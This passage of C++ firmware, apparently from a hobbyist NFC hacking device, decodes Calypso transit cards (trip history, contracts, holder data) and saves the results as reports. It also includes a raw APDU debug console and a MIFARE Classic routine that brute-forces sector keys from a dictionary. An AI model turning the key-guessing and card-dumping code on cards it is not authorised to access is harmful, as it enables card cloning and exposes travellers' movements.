  static const int md[12] = {31,28,31,30,31,30,31,31,30,31,30,31};
  int m = 0;
  for (; m < 12; m++) { uint32_t dm = md[m] + ((m == 1 && caly_leap(y)) ? 1 : 0); if (days < dm) break; days -= dm; }
  *Y = y; *M = m + 1; *D = (int)days + 1;
}

static String caly_trip_str(const Trip& t) {
  if (!t.valid) return String("(empty)");
  int Y, M, D; caly_days_to_date(t.day, &Y, &M, &D);
  char b[32];
  snprintf(b, sizeof(b), "%04d-%02d-%02d %02d:%02d", Y, M, D, t.minute / 60, t.minute % 60);
  return String(b);
}

struct Bits { const uint8_t* d; int n; int p; };
static uint32_t bget(Bits& b, int w) {
  uint32_t v = 0;
  while (w-- > 0 && b.p < b.n) { v = (v << 1) | ((b.d[b.p >> 3] >> (7 - (b.p & 7))) & 1); b.p++; }
  return v;
}
static const char* caly_transport(uint8_t t) {
  switch (t) { case 0: return "?"; case 1: return "bus"; case 2: return "coach"; case 3: return "metro";
    case 4: return "tram"; case 5: return "train"; case 6: return "ferry"; case 8: return "parking";
    case 9: return "taxi"; case 11: return "topup"; default: return "transp?"; }
}
static const char* caly_transition(uint8_t t) {
  switch (t) { case 1: return "entry"; case 2: return "exit"; case 4: return "control"; case 6: return "ic-in";
    case 7: return "ic-out"; case 9: return "cancel"; case 13: return "topup"; default: return "?"; }
}
static const char* caly_network(uint32_t nid) {
  switch (nid) { case 0x250901: return "Navigo (IDF)"; case 0x250908: return "KorriGo (Bretagne)";
    case 0x250916: return "Tisseo (Toulouse)"; case 0x250502: return "OuRA (Rhone-Alpes)";
    case 0x250000: return "Pass Pass (Hts-de-Fr)"; case 0x250064: return "TaM (Montpellier)";
    case 0x250912: return "Twisto (Caen)";
    case 0x250920: return "Envibus"; case 0x250921: return "Nouvelle-Aquitaine"; default: return "?"; }
}

// Environment (SFI 0x07)
static void caly_parse_env(const uint8_t* rec, int len, CalypsoCard& c) {
  Bits b{ rec, len * 8, 0 };
  c.env_version = bget(b, 6);
  uint32_t bm = bget(b, 7);
  static const uint16_t W[7] = { 24, 8, 14, 11, 16, 32, 0 };
  for (int i = 0; i < 7; i++) {
    if (!((bm >> i) & 1)) continue;
    uint32_t v = (i == 6) ? 0 : bget(b, W[i]);
    if (i == 0) c.networkId = v; else if (i == 2) c.env_validEnd = v;
  }
  c.env_ok = true;
}

// Event (SFI 0x08)
static void caly_parse_event(const uint8_t* rec, int len, Trip& t) {
  memset(&t, 0, sizeof(t));
  Bits b{ rec, len * 8, 0 };
  uint32_t date = bget(b, 14); t.day = date; t.minute = bget(b, 11);
  if (date == 0 || date == 0x3FFF) { t.valid = false; return; }
  t.valid = true;
  uint32_t bm = bget(b, 28);
  static const uint16_t W[28] = { 8,24,8,8,8,8,24,16,16,8,16,16,8,16,16,8,5,240,16,8,16,16,16,16,16,5,16,0 };
  uint32_t f[28]; bool has[28];
  for (int i = 0; i < 28; i++) {
    has[i] = (bm >> i) & 1; f[i] = 0;
    if (!has[i]) continue;
    if (i == 17) { b.p += 240; }
    else if (i == 27) { uint32_t nb = bget(b, 5); static const uint16_t NW[5] = {14,11,1,2,2}; for (int j=0;j<5;j++) if ((nb>>(4-j))&1) bget(b, NW[j]); }
    else f[i] = bget(b, W[i]);
  }
  if (has[2])  { t.ec = f[2];     t.has_ec = true; }
  if (has[3])  { t.result = f[3]; t.has_result = true; }
  if (has[4])  { t.prov = f[4];   t.has_prov = true; }
  if (has[8])  { t.loc = f[8];    t.has_loc = true; }
  if (has[11]) { t.line = f[11];  t.has_line = true; }
  if (has[25]) { t.cptr = f[25];  t.has_cptr = true; }
}

// Contract (SFI 0x09/0x06)
static void caly_parse_contract(const uint8_t* rec, int len, Contract& c) {
  memset(&c, 0, sizeof(c));
  bool empty = true;
  for (int i = 0; i < len; i++) if (rec[i] != 0 && rec[i] != 0xFF) { empty = false; break; }
  c.raw_nonempty = !empty;
  if (empty) return;
  c.present = true;
  Bits b{ rec, len * 8, 0 };
  uint32_t bm = bget(b, 7);
  if ((bm >> 0) & 1) c.provider = bget(b, 8);
  if ((bm >> 1) & 1) c.tariff   = bget(b, 16);
  if ((bm >> 2) & 1) bget(b, 32);
  if ((bm >> 3) & 1) bget(b, 8);
  if ((bm >> 4) & 1) { uint32_t vb = bget(b, 2);
    if ((vb >> 0) & 1) c.startDate = bget(b, 14);
    if ((vb >> 1) & 1) c.endDate   = bget(b, 14); }
  if ((bm >> 5) & 1) c.status = bget(b, 8);
}

static const char* caly_cstatus(uint8_t s) { return s == 0 ? "unused" : s == 1 ? "in-use" : s == 0xFF ? "expired" : "?"; }

// ---- completeness extras --------------------------------------------------
static bool caly_fci_startup(const uint8_t* fci, int len, uint8_t out[7]) {
  for (int i = 0; i + 2 < len; i++)
    if (fci[i] == 0x53 && fci[i + 1] == 0x07 && i + 2 + 7 <= len) { memcpy(out, fci + i + 2, 7); return true; }
  return false;
}
static const char* caly_apptype(uint8_t t) {
  if (t >= 0x20) return "Calypso Rev3"; if (t >= 0x10) return "Calypso Rev2"; return "?"; }

static bool caly_bcd_date(const uint8_t* p, char* out, int osz) {
  uint8_t yy = (p[0] >> 4) * 10 + (p[0] & 0xF), mm = (p[1] >> 4) * 10 + (p[1] & 0xF), dd = (p[2] >> 4) * 10 + (p[2] & 0xF);
  if ((p[0] & 0xF) > 9 || (p[1] & 0xF) > 9 || (p[2] & 0xF) > 9) return false;
  if (mm < 1 || mm > 12 || dd < 1 || dd > 31) return false;
  snprintf(out, osz, "20%02u-%02u-%02u", yy, mm, dd); return true;
}

static void caly_read_extras(CalypsoCard& c) {
  uint8_t buf[260]; int n;
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  n = caly_read(CALY_SFI_ICC, 1, buf, sizeof(buf));
  if (n > 0) { c.icc_len = n > 32 ? 32 : n; memcpy(c.icc_raw, buf, c.icc_len); }
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  n = caly_read(CALY_SFI_ENV, 2, buf, sizeof(buf));
  if (n > 0) { bool e = true; for (int i = 0; i < n; i++) if (buf[i] && buf[i] != 0xFF) { e = false; break; }
    if (!e) { c.holder_len = n > 32 ? 32 : n; memcpy(c.holder_raw, buf, c.holder_len); c.holder_ok = true; } }
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  for (int rec = 1; rec <= 3; rec++) {
    n = caly_read(CALY_SFI_LOAD, rec, buf, sizeof(buf)); if (n < 0) break;
    bool e = true; for (int i = 0; i < n; i++) if (buf[i] && buf[i] != 0xFF) { e = false; break; }
    if (e) continue;
    if (c.nload < 3) { int L = n > 24 ? 24 : n; memcpy(c.load_raw[c.nload], buf, L); c.load_len[c.nload] = L; c.nload++; }
  }
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  n = caly_read(0x19, 1, buf, sizeof(buf));
  if (n > 0) { c.counter_len = n > 32 ? 32 : n; memcpy(c.counter_raw, buf, c.counter_len); c.counter_ok = true;
    if (n >= 3) c.counter_val = ((uint32_t)buf[0] << 16) | ((uint32_t)buf[1] << 8) | buf[2]; }
}

// ---- full read ------------------------------------------------------------
static bool caly_dump(CalypsoCard& c) {
  memset(&c, 0, sizeof(c));
  uint8_t buf[300];
  caly_isob_begin();
  if (!caly_reqb(c.pupi, &c.fsci)) { caly_isob_end(); return false; }
  if (!caly_attrib(c.pupi, c.fsci)) { caly_isob_end(); return false; }
  c.ok = true;
  delay(1);
  for (int a = 0; a < 3 && !c.app_present; a++) {
    c.app_present = caly_select(AID_1TIC, sizeof(AID_1TIC));
    if (!c.app_present) delay(5);
  }
  if (c.app_present) {
    { uint8_t fci[64]; int fl = 0; caly_select(AID_1TIC, sizeof(AID_1TIC), fci, &fl, sizeof(fci));
      if (caly_fci_startup(fci, fl, c.startup)) c.startup_ok = true; }
    int n = caly_read(CALY_SFI_ICC, 1, buf, sizeof(buf));
    if (n >= 22) {
      memcpy(c.chip, buf + 16, 4);
      c.country = ((uint16_t)buf[20] << 8) | buf[21];
      c.icc_ok = true;
    }
    caly_select(AID_1TIC, sizeof(AID_1TIC));
    n = caly_read(CALY_SFI_ENV, 1, buf, sizeof(buf));
    if (n > 0) caly_parse_env(buf, n, c);
    caly_select(AID_1TIC, sizeof(AID_1TIC));
    for (int rec = 1; rec <= 8; rec++) {
      int r = caly_read(CALY_SFI_EVENTS, rec, buf, sizeof(buf));
      if (r < 4) break;
      caly_parse_event(buf, r, c.trips[c.ntrips]);
      c.ntrips++;
      if (c.ntrips >= (int)(sizeof(c.trips) / sizeof(c.trips[0]))) break;
    }
    const uint8_t csfi[2] = { CALY_SFI_CONTRACT, 0x06 };
    for (int s = 0; s < 2; s++) {
      caly_select(AID_1TIC, sizeof(AID_1TIC));
      for (int rec = 1; rec <= 4; rec++) {
        int r = caly_read(csfi[s], rec, buf, sizeof(buf));
        if (r < 0) break;
        if (c.ncontract_rec < (int)(sizeof(c.contracts)/sizeof(c.contracts[0]))) {
          Contract ct; caly_parse_contract(buf, r, ct);
          if (ct.raw_nonempty) { c.contracts[c.ncontract_rec++] = ct; c.ncontracts++; }
        }
      }
    }
    caly_read_extras(c);
  }
  c.app2_present = caly_select(AID_APP2, sizeof(AID_APP2));
  caly_isob_end();
  return true;
}

static void caly_print_extras(Print& o, const CalypsoCard& c) {
  if (c.startup_ok) { const uint8_t* s = c.startup;
    o.printf("Startup: platform=%02X appType=%02X(%s) subtype=%02X swIssuer=%02X swVer=%02X.%02X\n",
      s[1], s[2], caly_apptype(s[2]), s[3], s[4], s[5], s[6]); }
  if (c.icc_len) {
    o.print("ICC raw:"); for (int i = 0; i < c.icc_len; i++) o.printf(" %02X", c.icc_raw[i]); o.println();
    o.printf("  chip=%02X%02X%02X%02X country=%04X (tail = card/perso/mfg data)\n",
      c.chip[0], c.chip[1], c.chip[2], c.chip[3], c.country); }
  if (c.holder_ok) { o.print("Holder/perso (SFI07 r2):");
    for (int i = 0; i < c.holder_len; i++) o.printf(" %02X", c.holder_raw[i]); o.println(); }
  else o.println("Holder: none (anonymous card)");
  if (c.nload) { o.printf("Load/sale history (%d):\n", c.nload);
    for (int i = 0; i < c.nload; i++) { o.printf("  %d:", i + 1);
      for (int j = 0; j < c.load_len[i]; j++) o.printf(" %02X", c.load_raw[i][j]);
      char db[16]; if (c.load_len[i] >= 3 && caly_bcd_date(c.load_raw[i], db, sizeof(db))) o.printf("  (date %s?)", db);
      o.println(); } }
  if (c.counter_ok) { o.printf("Counter (SFI19): contract#1=%lu  raw:", (unsigned long)c.counter_val);
    for (int i = 0; i < c.counter_len && i < 12; i++) o.printf(" %02X", c.counter_raw[i]); o.println(); }
}

static void caly_write_report(const CalypsoCard& c) {
  if (!evilFS().exists("/evil")) evilFS().mkdir("/evil");
  if (!evilFS().exists("/evil/nfc")) evilFS().mkdir("/evil/nfc");
  if (!evilFS().exists("/evil/nfc/calypso")) evilFS().mkdir("/evil/nfc/calypso");
  char path[72];
  snprintf(path, sizeof(path), "/evil/nfc/calypso/%02X%02X%02X%02X_decoded.txt",
           c.pupi[0], c.pupi[1], c.pupi[2], c.pupi[3]);
  File f = evilFS().open(path, FILE_WRITE);
  if (!f) return;
  f.println("Calypso / Intercode decoded (Evil-Cardputer, read-only)");
  f.printf("PUPI %02X%02X%02X%02X  country %04X\n", c.pupi[0], c.pupi[1], c.pupi[2], c.pupi[3], c.country);
  if (c.env_ok) {
    f.printf("Network %06lX (%s) net %03lX\n", (unsigned long)c.networkId, caly_network(c.networkId), (unsigned long)(c.networkId & 0xFFF));
    if (c.env_validEnd) { int Y, M, D; caly_days_to_date(c.env_validEnd, &Y, &M, &D); f.printf("App valid until %04d-%02d-%02d\n", Y, M, D); }
  }
  f.printf("Trips (%d):\n", c.ntrips);
  for (int i = 0; i < c.ntrips; i++) {
    const Trip& t = c.trips[i];
    if (!t.valid) { f.printf("  %d: (empty)\n", i + 1); continue; }
    int Y, M, D; caly_days_to_date(t.day, &Y, &M, &D);
    f.printf("  %d: %04d-%02d-%02d %02d:%02d", i + 1, Y, M, D, t.minute / 60, t.minute % 60);
    if (t.has_ec) f.printf(" %s/%s", caly_transport(t.ec >> 4), caly_transition(t.ec & 0xF));
    if (t.has_prov) f.printf(" op%u", t.prov);
    if (t.has_loc) f.printf(" stop%u", t.loc);
    if (t.has_line) f.printf(" line%u", t.line);
    if (t.has_cptr) f.printf(" c#%u", t.cptr);
    if (t.has_result && t.result) f.printf(" REJECTED(%u)", t.result);
    f.println();
  }
  f.printf("Contracts (%d):\n", c.ncontract_rec);
  for (int i = 0; i < c.ncontract_rec; i++) {
    const Contract& ct = c.contracts[i];
    f.printf("  %d: provider=%u tariff=%u status=%s", i + 1, ct.provider, ct.tariff, caly_cstatus(ct.status));
    if (ct.startDate) { int Y, M, D; caly_days_to_date(ct.startDate, &Y, &M, &D); f.printf(" from %04d-%02d-%02d", Y, M, D); }
    if (ct.endDate) { int Y, M, D; caly_days_to_date(ct.endDate, &Y, &M, &D); f.printf(" to %04d-%02d-%02d", Y, M, D); }
    f.println();
  }
  caly_print_extras(f, c);
  f.close();
}

// ---- serial debug harness helpers (nfcb) ----------------------------------
inline void dbg_hex(const char* tag, const uint8_t* d, int n) {
  Serial.printf("  %s (%d):", tag, n);
  for (int i = 0; i < n && i < 64; i++) Serial.printf(" %02X", d[i]);
  Serial.println();
}

inline int dbg_parse_hex(const String& s, uint8_t* out, int max) {
  int n = 0; int hi = -1;
  for (int i = 0; i < (int)s.length() && n < max; i++) {
    char c = s[i]; int v;
    if (c >= '0' && c <= '9') v = c - '0';
    else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
    else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
    else continue;
    if (hi < 0) hi = v; else { out[n++] = (uint8_t)((hi << 4) | v); hi = -1; }
  }
  return n;
}

inline void dbg_regs() {
  Serial.printf("  REGS mode(03)=%02X aux(0A)=%02X rxc1(0B)=%02X rxc2(0C)=%02X rxc3(0D)=%02X rxc4(0E)=%02X txd(28)=%02X corr1(B.0C)=%02X corr2(B.0D)=%02X\n",
    nfc_rr(0x03), nfc_rr(0x0A), nfc_rr(0x0B), nfc_rr(0x0C), nfc_rr(0x0D), nfc_rr(0x0E),
    nfc_rr(0x28), nfc_rr_b(0x0C), nfc_rr_b(0x0D));
}

inline void dbg_fieldcycle() {
  nfc_cmd(NFC_CMD_STOP_ALL);
  nfc_wr(0x02, 0xC0);      // OP_CTRL: en|rx_en, tx_en=0 -> field OFF
  delay(6);
  nfc_wr(0x02, 0xC8);      // en|rx_en|tx_en
  nfc_cmd(NFC_CMD_FIELD_ON);
  delay(12);
}

inline bool dbg_reqb(uint8_t pupi[4], uint8_t* fsci) {
  uint8_t reqb[3] = { 0x05, 0x00, 0x00 };   // REQB, 1 slot
  int rl = 0; uint8_t* rx = nfc_transceive(reqb, 3, &rl, 60);
  if (!rx || rl < 12 || rx[0] != 0x50) { Serial.println("  REQB: no ATQB"); return false; }
  dbg_hex("ATQB", rx, rl);
  memcpy(pupi, rx + 1, 4);
  *fsci = (rl >= 11) ? (rx[10] >> 4) : 8;
  return true;
}

inline int dbg_raw_tx(const uint8_t* tx, int len, uint8_t* out, int omax, int timeout,
                      bool stopall, bool resetgain) {
  if (stopall) nfc_cmd(NFC_CMD_STOP_ALL);
  if (resetgain) nfc_cmd(NFC_CMD_RESET_GAIN);
  uint8_t tmr = nfc_rr(NFC_TIMER_EMV);
  int step = (tmr & 0x01) ? 4096 : 64;
  uint32_t nrt = (uint32_t)(timeout > 0 ? timeout : 1) * 13560UL / step;
  if (nrt > 0xFFFF) nrt = 0xFFFF;
  nfc_wr(NFC_NRT1, (nrt >> 8) & 0xFF);
  nfc_wr(NFC_NRT1 + 1, nrt & 0xFF);
  nfc_rr(0x1A); nfc_rr(0x1B); nfc_rr(NFC_IRQ_ERR); nfc_rr(NFC_IRQ_TGT);
  nfc_cmd(NFC_CMD_CLEAR_FIFO);
  nfc_fifo_w(tx, len);
  int b = len << 3;
  nfc_wr(NFC_TX_BYTES1, (b >> 8) & 0xFF);
  nfc_wr(NFC_TX_BYTES1 + 1, b & 0xFF);
  nfc_cmd(NFC_CMD_TX_CRC);
  unsigned long dl = millis() + (timeout > 0 ? timeout : 600) + 10;
  while (millis() < dl) {
    uint8_t m = nfc_rr(0x1A), t = nfc_rr(0x1B);
    if (m & 0x10) break;
    if (m & 0x04) break;
    if (t & 0x40) break;
    delayMicroseconds(200);
  }
  int n = nfc_rr(NFC_FIFO_STA1);
  n |= ((nfc_rr(NFC_FIFO_STA1 + 1) >> 6) & 0x03) << 8;
  if (n > 0 && n <= omax) return nfc_fifo_r(out, n);
  return 0;
}

inline void dbg_strategies() {
  static const uint8_t SEL[] = { 0x02, 0x00,0xA4,0x04,0x00,0x08, 0x31,0x54,0x49,0x43,0x2E,0x49,0x43,0x41, 0x00 };
  uint8_t pupi[4], fsci = 8, out[64]; int on;
  dbg_fieldcycle();
  if (!dbg_reqb(pupi, &fsci)) { Serial.println("  no card"); return; }
  uint8_t at[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0; uint8_t* r = nfc_transceive(at, 9, &rl, 300);
  if (r && rl >= 1) dbg_hex("ATTRIB<", r, rl); else { Serial.println("  ATTRIB failed"); return; }
  nfc_i_block_num = 0;
  on = dbg_raw_tx(SEL, sizeof(SEL), out, 64, 600, false, false);
  Serial.print("S1 noStop/noGain: "); if (on) dbg_hex("", out, on); else Serial.println("no resp");
  on = dbg_raw_tx(SEL, sizeof(SEL), out, 64, 600, false, true);
  Serial.print("S2 noStop/gain:   "); if (on) dbg_hex("", out, on); else Serial.println("no resp");
  nfc_cmd(NFC_CMD_UNMASK_RX);
  on = dbg_raw_tx(SEL, sizeof(SEL), out, 64, 600, false, false);
  Serial.print("S3 unmask+noStop: "); if (on) dbg_hex("", out, on); else Serial.println("no resp");
  on = dbg_raw_tx(SEL, sizeof(SEL), out, 64, 600, true, true);
  Serial.print("S4 stop/gain:     "); if (on) dbg_hex("", out, on); else Serial.println("no resp");
}

inline void dbg_experiment(const char* label, uint8_t p1, uint8_t p2auto, uint8_t p3, uint8_t p4,
                           int delayms, const uint8_t* frame, int flen, int timeout) {
  uint8_t pupi[4], fsci = 8;
  Serial.printf("[%s]\n", label);
  dbg_fieldcycle();
  if (!dbg_reqb(pupi, &fsci)) return;
  uint8_t p2 = (p2auto == 0xFF) ? 0x08 : p2auto;
  uint8_t at[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], p1, p2, p3, p4 };
  dbg_hex("ATTRIB>", at, 9);
  int rl = 0; uint8_t* rx = nfc_transceive(at, 9, &rl, 300);
  if (rx && rl >= 1) dbg_hex("ATTRIB<", rx, rl); else { Serial.println("  ATTRIB: no resp"); return; }
  nfc_i_block_num = 0;
  if (delayms > 0) delay(delayms);
  dbg_hex("FRAME>", frame, flen);
  rl = 0; rx = nfc_transceive((uint8_t*)frame, flen, &rl, timeout);
  if (rx && rl >= 1) dbg_hex("FRAME<", rx, rl); else Serial.println("  FRAME: no resp (timeout)");
}

inline void dbg_dump_all() {
  dbg_fieldcycle();
  uint8_t pupi[4], fsci = 8;
  if (!dbg_reqb(pupi, &fsci)) { Serial.println("  no card"); return; }
  uint8_t at[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0; uint8_t* r = nfc_transceive(at, 9, &rl, 300);
  if (!(r && rl >= 1)) { Serial.println("  ATTRIB fail"); return; }
  nfc_i_block_num = 0; delay(1);
  Serial.printf("PUPI %02X%02X%02X%02X  FSCI %d\n", pupi[0], pupi[1], pupi[2], pupi[3], fsci);
  struct App { const char* name; const uint8_t* aid; int alen; };
  App apps[2] = { { "1TIC.ICA", AID_1TIC, (int)sizeof(AID_1TIC) },
                  { "2nd-app",  AID_APP2, (int)sizeof(AID_APP2) } };
  uint8_t fci[260]; int fl;
  for (int ai = 0; ai < 2; ai++) {
    Serial.printf("=== SELECT %s ===\n", apps[ai].name);
    if (!caly_select(apps[ai].aid, apps[ai].alen, fci, &fl, sizeof(fci))) { Serial.println("  not present"); continue; }
    dbg_hex("FCI", fci, fl);
    for (int sfi = 1; sfi <= 30; sfi++) {
      caly_select(apps[ai].aid, apps[ai].alen);
      for (int rec = 1; rec <= 16; rec++) {
        uint8_t buf[260];
        int n = caly_read((uint8_t)sfi, (uint8_t)rec, buf, sizeof(buf));
        if (n < 0) {
          if (rec == 1) Serial.printf("  SFI %02X r1 -> err %d (bn=%d)\n", sfi, n, nfc_i_block_num);
          break;
        }
        char tag[20]; snprintf(tag, sizeof(tag), "SFI %02X r%d bn%d", sfi, rec, nfc_i_block_num);
        dbg_hex(tag, buf, n);
      }
    }
  }
}

inline void dbg_apdu_seq(const String& hexlist) {
  dbg_fieldcycle();
  uint8_t pupi[4], fsci = 8;
  if (!dbg_reqb(pupi, &fsci)) { Serial.println("  no card"); return; }
  uint8_t at[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0; uint8_t* r = nfc_transceive(at, 9, &rl, 300);
  if (!(r && rl >= 1)) { Serial.println("  ATTRIB fail"); return; }
  nfc_i_block_num = 0; delay(1);
  int i = 0, L = hexlist.length();
  while (i < L) {
    while (i < L && hexlist[i] == ' ') i++;
    int j = i; while (j < L && hexlist[j] != ' ') j++;
    if (j > i) {
      uint8_t apdu[280]; int n = dbg_parse_hex(hexlist.substring(i, j), apdu, sizeof(apdu));
      if (n > 0) {
        dbg_hex("Tx", apdu, n);
        int xl = 0; uint8_t* xr = nfc_transceive_apdu(apdu, n, &xl, 1000);
        if (xr && xl >= 1) dbg_hex("Rx", xr, xl); else Serial.println("  Rx: (no resp)");
      }
    }
    i = j;
  }
}

// Full Calypso decode into a CalypsoCard (ISO-B scan -> ICC/ENV/EVENTS/CONTRACTS/extras).
// Extracted verbatim from dbg_decode so the on-screen 'S' (save full report) and the serial
// `nfcb` console share ONE proven sequence. Returns true if the 1TIC app answered (card present).
// No Serial output: callers render/print from the populated struct. Self-contained (own field
// cycle + REQB), so it can run a fresh scan from the UI after the on-screen session has ended.
inline bool caly_decode_card(CalypsoCard& c) {
  memset(&c, 0, sizeof(c));
  dbg_fieldcycle();
  if (!caly_reqb(c.pupi, &c.fsci)) return false;
  uint8_t at[9] = { 0x1D, c.pupi[0], c.pupi[1], c.pupi[2], c.pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0; uint8_t* r = nfc_transceive(at, 9, &rl, 300);
  if (!(r && rl >= 1)) return false;
  nfc_i_block_num = 0; delay(1);
  { uint8_t fci[64]; int fl = 0;
    if (!caly_select(AID_1TIC, sizeof(AID_1TIC), fci, &fl, sizeof(fci))) return false;
    if (caly_fci_startup(fci, fl, c.startup)) c.startup_ok = true; }
  c.app_present = true;
  uint8_t buf[260]; int n;
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  n = caly_read(CALY_SFI_ICC, 1, buf, sizeof(buf));
  if (n >= 22) { memcpy(c.chip, buf + 16, 4); c.country = ((uint16_t)buf[20] << 8) | buf[21]; c.icc_ok = true; }
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  n = caly_read(CALY_SFI_ENV, 1, buf, sizeof(buf)); if (n > 0) caly_parse_env(buf, n, c);
  caly_select(AID_1TIC, sizeof(AID_1TIC));
  for (int rec = 1; rec <= 8; rec++) { n = caly_read(CALY_SFI_EVENTS, rec, buf, sizeof(buf)); if (n < 4) break; caly_parse_event(buf, n, c.trips[c.ntrips]); if (++c.ntrips >= 8) break; }
  const uint8_t csfi[2] = { CALY_SFI_CONTRACT, 0x06 };
  for (int s = 0; s < 2; s++) { caly_select(AID_1TIC, sizeof(AID_1TIC));
    for (int rec = 1; rec <= 4; rec++) { n = caly_read(csfi[s], rec, buf, sizeof(buf)); if (n < 0) break;
      if (c.ncontract_rec < 8) { Contract ct; caly_parse_contract(buf, n, ct); if (ct.raw_nonempty) { c.contracts[c.ncontract_rec++] = ct; c.ncontracts++; } } } }
  caly_read_extras(c);
  return c.app_present;
}

inline void dbg_decode() {
  CalypsoCard c;
  if (!caly_decode_card(c)) { Serial.println("  no card / app absent"); return; }

  Serial.printf("PUPI %02X%02X%02X%02X  country %04X\n", c.pupi[0], c.pupi[1], c.pupi[2], c.pupi[3], c.country);
  if (c.env_ok) { Serial.printf("Network %06lX (%s) net %03lX", (unsigned long)c.networkId, caly_network(c.networkId), (unsigned long)(c.networkId & 0xFFF));
    if (c.env_validEnd) { int Y,M,D; caly_days_to_date(c.env_validEnd,&Y,&M,&D); Serial.printf("  validUntil %04d-%02d-%02d",Y,M,D); } Serial.println(); }
  Serial.printf("Trips (%d):\n", c.ntrips);
  for (int i = 0; i < c.ntrips; i++) { const Trip& t = c.trips[i]; Serial.printf("  %d:", i + 1);
    if (!t.valid) { Serial.println(" (empty)"); continue; }
    int Y,M,D; caly_days_to_date(t.day,&Y,&M,&D);
    Serial.printf(" %04d-%02d-%02d %02d:%02d",Y,M,D,t.minute/60,t.minute%60);
    if (t.has_ec) Serial.printf(" %s/%s", caly_transport(t.ec>>4), caly_transition(t.ec&0xF));
    if (t.has_prov) Serial.printf(" op%u", t.prov);
    if (t.has_loc) Serial.printf(" stop%u", t.loc);
    if (t.has_line) Serial.printf(" line%u", t.line);
    if (t.has_cptr) Serial.printf(" c#%u", t.cptr);
    if (t.has_result && t.result) Serial.printf(" REJ(%u)", t.result);
    Serial.println();
  }
  Serial.printf("Contracts (%d):\n", c.ncontract_rec);
  for (int i = 0; i < c.ncontract_rec; i++) { const Contract& ct = c.contracts[i];
    Serial.printf("  %d: prov=%u tariff=%u status=%s", i + 1, ct.provider, ct.tariff, caly_cstatus(ct.status));
    if (ct.startDate) { int Y,M,D; caly_days_to_date(ct.startDate,&Y,&M,&D); Serial.printf(" from %04d-%02d-%02d",Y,M,D); }
    if (ct.endDate) { int Y,M,D; caly_days_to_date(ct.endDate,&Y,&M,&D); Serial.printf(" to %04d-%02d-%02d",Y,M,D); }
    Serial.println();
  }
  caly_print_extras(Serial, c);
  caly_write_report(c);
  Serial.println("saved: /evil/nfc/calypso/<pupi>_decoded.txt");
}

// Activate a Type-B card and SELECT 1TIC.ICA (for the crypto recon commands).
inline bool caly_open_1tic() {
  dbg_fieldcycle();
  uint8_t pupi[4], fsci = 8;
  if (!dbg_reqb(pupi, &fsci)) return false;
  uint8_t at[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0; uint8_t* r = nfc_transceive(at, 9, &rl, 300);
  if (!(r && rl >= 1)) return false;
  nfc_i_block_num = 0; delay(1);
  return caly_select(AID_1TIC, sizeof(AID_1TIC));
}

}  // namespace calypso

}  // namespace nfc_hat

// Headless MIFARE Classic read-all (V1 nfc_mifare_read_all, ino:50256), no display/
// keyboard: dictionary-auth each sector (recovered keys retried first), read its 4
// blocks into block_data, same [MF] Serial side-channel. Headless => no ENTER-skip /
// BACK-abort; a sector that fails all keys prints "all keys failed". Returns the
// number of sectors fully read (V1 nb; mfc prints that as "%d blocks:").
static int consoleMifareReadAll(nfc_hat::CardInfo& card, uint8_t block_data[][16], int max_blocks) {
  using namespace nfc_hat;
  int num_sectors = 16;
  if (card.sak == 0x18) num_sectors = 40;
  else if (card.sak == 0x09) num_sectors = 5;
  mfKeysEnsure(); int nk = (int)(g_mfKeys.size() / 6);
  int sectors_read = 0;
  int found[24]; int n_found = 0;      // keys already recovered -> retried first on each sector
  for (int sector = 0; sector < num_sectors; sector++) {
    int first_block = sector * 4;
    // Reactivate card between sectors (crypto state invalid after STOP_ALL).
    mf_auth_active = false; cmd(NFC_CMD_STOP_ALL); delay(3);
    wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
    wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
    CardInfo recard = activate();
    if (!recard.valid) { Serial.printf("[MF] Sector %d: reactivate failed\n", sector); continue; }
    bool auth_ok = false; int hit_idx = -1;
    s_fast = true;                             // short RF delays: card is already in the field
    for (int fi = 0; fi < n_found && !auth_ok; fi++) {       // phase 1: already-found keys
      auth_ok = mifare_auth(recard, first_block, &g_mfKeys[found[fi] * 6]);
      if (auth_ok) hit_idx = found[fi];
      else { recard = activate(); if (!recard.valid) break; }
    }
    for (int ki = 0; ki < nk && !auth_ok; ki++) {           // phase 2: full dictionary sweep
      auth_ok = mifare_auth(recard, first_block, &g_mfKeys[ki * 6]);
      if (auth_ok) hit_idx = ki;
      else { recard = activate(); if (!recard.valid) break; }
    }
    s_fast = false;
    if (auth_ok && hit_idx >= 0) {
      bool dup = false; for (int i = 0; i < n_found; i++) if (found[i] == hit_idx) { dup = true; break; }
      if (!dup && n_found < 24) found[n_found++] = hit_idx;
      Serial.printf("[MF] Sector %d: auth OK key #%d\n", sector, hit_idx);
    }
    if (!auth_ok) { Serial.printf("[MF] Sector %d: %s\n", sector, "all keys failed"); continue; }
    bool sector_ok = true;
    for (int b = 0; b < 4; b++) {
      int blk = first_block + b;
      if (blk >= max_blocks) break;
      if (mifare_read_block((uint8_t)blk, block_data[blk]) <= 0) { sector_ok = false; Serial.printf("[MF] Block %d read failed\n", blk); }
    }
    if (sector_ok) sectors_read++;
  }
  mf_auth_active = false; cmd(NFC_CMD_STOP_ALL);
  return sectors_read;
}

// TagTinker NFC bridge (evil:: scope, like the serial consoles below so callers forward-declare
// instead of pulling this whole header). ONE-shot read of an ESL/NDEF tag's code. Returns:
